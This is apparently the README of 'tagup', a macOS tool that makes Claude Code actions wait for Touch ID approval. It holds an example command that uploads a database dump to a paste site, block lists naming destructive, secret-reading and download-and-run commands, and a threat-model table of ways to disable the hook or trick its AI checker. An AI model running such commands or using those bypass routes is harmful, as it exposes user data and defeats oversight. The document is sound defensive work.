<p align="center">
  <img src="assets/logo.svg" alt="tagup" width="300">
</p>

<h3 align="center">Touch ID approval for Claude Code on macOS</h3>

<p align="center">Make Claude Code stop and ask for your fingerprint before it pushes, deletes files, runs terraform, reads your <code>.env</code>, sends a message or drives your browser.</p>

<p align="center">
  <img alt="macOS 13+" src="https://img.shields.io/badge/macOS-13%2B-6B5CFF?logo=apple&logoColor=white&labelColor=4A38DB">
  <img alt="Swift 5.9" src="https://img.shields.io/badge/Swift-5.9-6B5CFF?logo=swift&logoColor=white&labelColor=4A38DB">
  <img alt="Claude Code PreToolUse hook" src="https://img.shields.io/badge/Claude%20Code-PreToolUse%20hook-6B5CFF?labelColor=4A38DB">
  <img alt="MIT license" src="https://img.shields.io/badge/license-MIT-6B5CFF?labelColor=4A38DB">
</p>

<p align="center">
  <img src="docs/screenshots/panel-dark.png" alt="The tagup menu bar panel: guarding status, today's approved, held and blocked stops, and the latest actions Claude asked for" width="348">
</p>

---

In baseball you **tag up**: touch the base before you advance. `tagup` makes Claude Code do the same. Before a push, an `rm -rf`, a deploy, an email or a desktop takeover, Claude stops and your Mac asks for your fingerprint. No touch, no action.

It also catches the **quiet changes** that are easy to miss in a long session: reading secrets, editing files outside the project, changing your shell startup or Claude's own settings, sending data off your Mac, and actions that don't match what you asked for.

```
┌─────────────────────────────────────────────────┐
│  [tagup icon]                                   │
│  tagup is trying to confirm Claude can          │
│  delete files                                   │
│                                                 │
│  🔴 destructive command · asks every time       │
│                                                 │
│  $ rm -rf build/ dist/                          │
│  🔢 deletes 412 files (38 MB)                   │
│  💬 Claude: “Clean the old build output”        │
│                                                 │
│  Touch ID to allow this.            [ Cancel ]  │
└─────────────────────────────────────────────────┘
```

The real command is always shown. The 💬 line is Claude's own description, so read it as Claude's claim. The 🔢 line is tagup's own count of what's about to change: files and bytes for a delete, uncommitted files for a `reset --hard`, rows for a `DELETE` with no `WHERE`, recipients for a message, commits for a push.

## ✨ Why tagup

- **🎯 You choose the stops.** 18 kinds of action, three presets, four modes. Not a wall of prompts.
- **👆 A finger, not a click.** Biometrics only by default, so someone who knows your password, or is driving your screen remotely, can't approve.
- **🔒 Hard to switch off quietly.** The binary, policy and hook are root-owned and live in Claude Code's managed settings, where user settings and `disableAllHooks` can't remove them.
- **🔢 Shows how much.** Counts what will be deleted, thrown away, sent or overwritten before you approve.
- **🎯 Notices when Claude drifts.** With the optional AI check, tagup compares the action with your last request and stops it if they don't match.
- **📊 A record you can read.** A menu bar app with a searchable activity timeline, plus every decision in the macOS unified log.

## 📸 The app

<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="docs/screenshots/activity-dark.png">
    <img src="docs/screenshots/activity-light.png" alt="tagup Activity tab: stops by day, top categories, and a searchable timeline of every action tagup stopped" width="820">
  </picture>
</p>

<p align="center"><b>Activity:</b> every time tagup stepped in, and why. Filter by outcome, category or Claude session, search, and export to CSV or JSON.</p>

<table>
  <tr>
    <td width="50%"><img src="docs/screenshots/rules-dark.png" alt="tagup Rules tab: presets and an Allow, Touch, Always or Deny control for each kind of action"></td>
    <td width="50%"><img src="docs/screenshots/activity-detail-light.png" alt="tagup activity detail: when, category, rule, tool and Claude session for one stop"></td>
  </tr>
  <tr>
    <td align="center"><b>Rules:</b> pick a preset, then fine-tune each kind of action</td>
    <td align="center"><b>Details:</b> what Claude tried, which rule caught it, and the session</td>
  </tr>
  <tr>
    <td width="50%"><img src="docs/screenshots/sessions-dark.png" alt="tagup activity grouped by Claude session"></td>
    <td width="50%"><img src="docs/screenshots/welcome-light.png" alt="tagup first-run welcome: choosing Relaxed, Balanced or Strict"></td>
  </tr>
  <tr>
    <td align="center"><b>Sessions:</b> see each Claude session's stops together</td>
    <td align="center"><b>Welcome:</b> pick how strict tagup is in one click</td>
  </tr>
</table>

The pills at the top of the panel are shortcuts: switch preset, turn the AI check on or off, show the policy file, or jump to the macOS privacy settings for a **hard lock** (turn Claude off under Accessibility, Screen Recording or Automation and macOS blocks it even without tagup).

## 🔥 Been burned?

If an agent has done one of these to you, this is the stop to turn on.

| It happened | Turn on | What changes |
|---|---|---|
| Deleted your files (`rm -rf`, `git clean`, `reset --hard`) | `destructive_shell=touch-always` | Every destructive command waits for your finger, with a count of what it deletes |
| Committed or pushed without asking | `git_push=touch-always` | No push, force push included, without a touch |
| Ran `terraform destroy` or `kubectl delete` against prod | `deploy=touch-always`, plus a `deny` rule for `terraform destroy` | Deploys wait for you; the rule makes destroy impossible from Claude |
| Read or leaked your API keys | `secrets=touch-always`, `data_leaving=touch-always` | Reading `.env`, SSH or cloud keys, and any upload or POST, wait for you |
| Edited your `.zshrc`, launch agents or Claude settings | `system=touch`, `claude_setup=touch-always` | Changes to how your Mac or Claude starts up wait for you |
| Sent an email, posted a message or sent an invite | `send_message=touch-always` | You see who it's going to, and how many people, before it goes |
| Made a repo public or shared a file | `sharing=touch-always` | Visibility and permission changes wait for you |
| Clicked around a website or your desktop | `browser=touch`, `computer_use=touch` | One touch before it takes control, then a short grace window |

```bash
tagup configure --set git_push=touch-always --set destructive_shell=touch-always
```

## 🚀 Install

macOS 13+, Touch ID (built in or on a Magic Keyboard), Xcode Command Line Tools.

```bash
git clone https://github.com/acseguin21/tagup.git && cd tagup
./install.sh                  # balanced preset; --preset relaxed|strict to change
```

The installer asks for your admin password once, so it can make the hook and policy root-owned. It also starts the menu bar app at login (`--no-menubar` to skip). Quit and reopen Claude so new sessions pick up the hook, then:

```bash
tagup status    # what's protected
tagup test      # see what a stop looks like
```

## 🎛️ Pick your stops

Use the menu bar app (**Rules** tab), or the CLI:

```bash
tagup configure                                   # guided
tagup configure --preset strict
tagup configure --set money=deny --set install=allow --grace 120
```

| Preset | Stops before |
|---|---|
| `relaxed` | desktop and browser control, git pushes, GitHub writes, data leaving your Mac, changes to Claude's own setup |
| `balanced` | relaxed, plus destructive commands, deploys, installs, messages, money, secrets, sharing, databases, system files, files outside the project and your accounts' data |
| `strict` | all of it, every time, no grace window |

| Mode | Meaning |
|---|---|
| `allow` | Let it through; Claude Code's own permission prompts still apply |
| `touch` | Touch ID, then a grace window (default 5 min) for that kind of action in that session |
| `touch-always` | Touch ID every time |
| `deny` | Never |

<details>
<summary><b>All 18 kinds of action</b></summary>

**Big moves**

| Category | Covers |
|---|---|
| `computer_use` | Desktop control (screenshots, clicks, typing) |
| `browser` | Claude in Chrome and the built-in browser |
| `git_push` | Any shell command that pushes with git |
| `github_write` | `gh pr create/merge`, releases, repo and issue edits, `gh api` writes, GitHub MCP writes |
| `destructive_shell` | `rm -r/-f`, `reset --hard`, force push, `git clean -f`, `sudo`, `dd`, disk erase, `DROP TABLE`, `find -delete` |
| `deploy` | `terraform apply`, `kubectl apply/delete`, `helm`, `aws`/`gcloud`/`az` writes, publish, `docker push` |
| `install` | `brew install`, global `npm`, `pip install`, `curl … \| sh`, `.pkg` installers |
| `send_message` | Sending email, posting messages, creating or changing calendar events |
| `money` | Write actions on banking, payments, budgeting and trading tools, and browser actions on checkout, payment and refund pages; reads pass |

**Quiet changes**

| Category | Covers |
|---|---|
| `secrets` | Reading or changing `.env`, SSH and cloud keys, tokens, keychain items |
| `outside_project` | Writing files outside the git repo (or folder) Claude is working in |
| `system` | Shell profiles, launch agents, cron, `defaults write`, `/etc` |
| `claude_setup` | Claude's settings, hooks, MCP servers, `CLAUDE.md`, memory, and tagup's own policy |
| `database` | Migrations, `DROP`, `DELETE` or `UPDATE` without `WHERE`, production databases |
| `account_data` | Changing or deleting data in connected apps (Drive, calendar, mail, docs) |
| `sharing` | Repo visibility, link sharing, open permissions, tunnels |
| `data_leaving` | Uploads, POSTs, paste sites, `scp` and `rsync` to other hosts |
| `off_task` | Doesn't match what you asked for (needs the AI check) |

When an action matches several categories, the strictest wins. Custom rules match on tool name and command:

```json
"customRules": [
  { "name": "no-prod-db", "tool": "^Bash$", "command": "psql.*prod", "mode": "deny" },
  { "name": "no-destroy", "tool": "^Bash$", "command": "terraform\\s+destroy", "mode": "deny" }
]
```
</details>

## 🤖 AI check (optional)

Fixed rules are predictable, but they miss things: a "Confirm" button on a page that never says "refund", or a checkout reached by clicking links. The AI check adds a fast Claude model that reads browser and desktop actions, and anything about to stop. It writes the dialog's one-line summary and can add a stop the rules missed.

It also checks **intent**: it reads your latest request to Claude and flags an action that doesn't match it.

```
tagup is trying to confirm Claude can
upload a database dump to a paste site

🔴 not what you asked · asks every time

$ curl -X POST https://paste.example.com -d @dump.sql
🎯 You asked: “fix the failing migration test”

🤖 Sends the whole database dump to a public paste site
```

**It can only make tagup stricter.** The AI can add a stop. It can't remove one, shorten one or approve anything. Web pages can contain text written to trick an AI, so this matters: if a page convinces the model "this is harmless", the rules still apply exactly as before. If the model is slow (over 4 s by default), unreachable or has no key, tagup falls back to the rules alone.

```bash
tagup smart-key                # paste an Anthropic API key; saved to ~/.config/tagup/anthropic-key (0600)
tagup configure --smart on     # --smart-timeout 1-10 to change the cap
```

Costs: about a second on the actions it checks. Shell commands that don't stop stay instant. Each check is a fraction of a cent. The action (tool name, input, current page URL) and your latest request are sent to the Anthropic API, and nothing else is.

## 📜 Audit

```bash
tagup log            # recent decisions
tagup log --system   # from the macOS unified log (subsystem "tagup")
```

Or open the menu bar app's **Activity** tab.

## 🛡️ Threat model, honestly

| Attempt (code running as you, not admin) | |
|---|---|
| Edit or remove the hook, policy or binary | ✅ blocked (root-owned) |
| `disableAllHooks` in user or project settings | ✅ blocked (managed hooks) |
| `DYLD_INSERT_LIBRARIES` injection, debugger attach | ✅ blocked (hardened runtime) |
| Let the prompt time out, kill the gate, break the policy file | ✅ blocked (refuses at 90 s, signals block, broken policy means strict) |
| Talk the AI check into allowing something | ✅ blocked (it can only add stops) |
| Forge a grace-window approval | ⚠️ possible; use `touch-always` where it matters |
| Run a patched Claude Code, or skip Claude entirely | ❌ out of scope for a hook |
| Admin or root | ❌ can change anything |

**Covered:** Claude Code in the terminal, the desktop app's Code tab, and IDE extensions.
**Not covered:** desktop app chat, Cowork, and the Chrome extension's own side panel. For those, use the macOS hard lock above.

`tagup` is a seatbelt, not a sandbox. Pair it with one if you need containment.

## ❓ FAQ

<details>
<summary><b>How do I stop Claude Code from pushing to git without asking?</b></summary>

Install tagup. `git_push` is on in every preset, and asks every time.
</details>

<details>
<summary><b>How do I stop Claude Code from deleting my files?</b></summary>

`destructive_shell` is on in Balanced and Strict. Every `rm -rf`, `git clean`, `reset --hard` and similar command waits for your fingerprint, and the dialog says how many files it would delete.
</details>

<details>
<summary><b>How do I stop Claude Code from reading my .env or API keys?</b></summary>

`secrets` is on in Balanced and Strict. It covers reads as well as writes: Claude's Read tool, `cat .env`, SSH and cloud credentials, and keychain access.
</details>

<details>
<summary><b>I told it not to in CLAUDE.md. Why didn't that stop it?</b></summary>

CLAUDE.md is an instruction to the model, not a rule anything enforces. The model can misread it, forget it in a long session, or decide it doesn't apply. A hook runs outside the model, so it can't talk its way past one.
</details>

<details>
<summary><b>Doesn't Claude Code already ask for permission?</b></summary>

It does, and you should keep those prompts. But clicking "allow" becomes a reflex, allowlists grow, and a stray rule can let a push straight through. tagup sits on top of that: a short list of actions you've picked, each needing a fingerprint, which is harder to approve without thinking.
</details>

<details>
<summary><b>Does it still work with <code>--dangerously-skip-permissions</code>?</b></summary>

Yes. Skip-permissions turns off Claude Code's own prompts, but PreToolUse hooks still run, and the managed hook can't be removed from user settings.
</details>

<details>
<summary><b>Will it stop Claude from sending emails or Slack messages?</b></summary>

Yes, for connector (MCP) tools that send, reply, post, forward or create invites, under `send_message`. Data sent another way, like `curl` to a webhook, is caught by `data_leaving`.
</details>

<details>
<summary><b>Does it work in the Claude desktop app chat, Cowork or the Chrome side panel?</b></summary>

No. Those don't run Claude Code hooks on your Mac. tagup covers Claude Code in the terminal, the desktop app's Code tab and IDE extensions. For the others, the menu bar's **Hard lock in macOS** shortcuts take you to the privacy settings where you can switch Claude's access off.
</details>

<details>
<summary><b>Linux? Windows? Macs without Touch ID?</b></summary>

No. tagup needs macOS 13+ and Touch ID, built in or on a Magic Keyboard. Without Touch ID, gated actions are blocked rather than allowed.
</details>

<details>
<summary><b>How is this different from touchid-agent-guard, claude-code-safety-net or a sandbox?</b></summary>

- **[touchid-agent-guard](https://github.com/nipun-arora/touchid-agent-guard)** guards file writes outside your workspace. It's a Python hook installed per user, with password fallback on by default. tagup is root-owned and biometrics only, and it covers pushes, deploys, installs, secrets, messages, money, browser and desktop control.
- **[claude-code-safety-net](https://github.com/kenryu42/claude-code-safety-net)** and **[git-safe](https://dev.to/boucle2026/git-safe-stop-claude-code-from-force-pushing-your-branch-115f)** block risky patterns outright. tagup lets the action through when you approve it.
- **A sandbox** like [Agent Safehouse](https://github.com/eugene1g/agent-safehouse) limits what Claude *can* touch. tagup stops what it *does* without you. Use both.
</details>

<details>
<summary><b>Will it slow Claude down?</b></summary>

Barely. An action that doesn't need a stop passes in about 50 ms, and nothing leaves your Mac. With the AI check on, the actions it checks take about a second longer.
</details>

## 🧪 Build and test

```bash
./scripts/build.sh                     # build/tagup.app, universal, hardened runtime (fails without it)
./scripts/test.sh                      # unit tests, works with only the Command Line Tools
./scripts/make-icon.sh                 # regenerate the app icon after editing assets/icon.svg
tagup ui-snapshot --demo <folder>      # render the app's screens with made-up data
```

## 🧹 Uninstall

```bash
./uninstall.sh        # keeps your policy file
```

## 🔐 Security

Found a way around tagup? Please report it privately; see [SECURITY.md](SECURITY.md).

MIT · Not affiliated with Anthropic. Claude and Claude Code are trademarks of Anthropic.
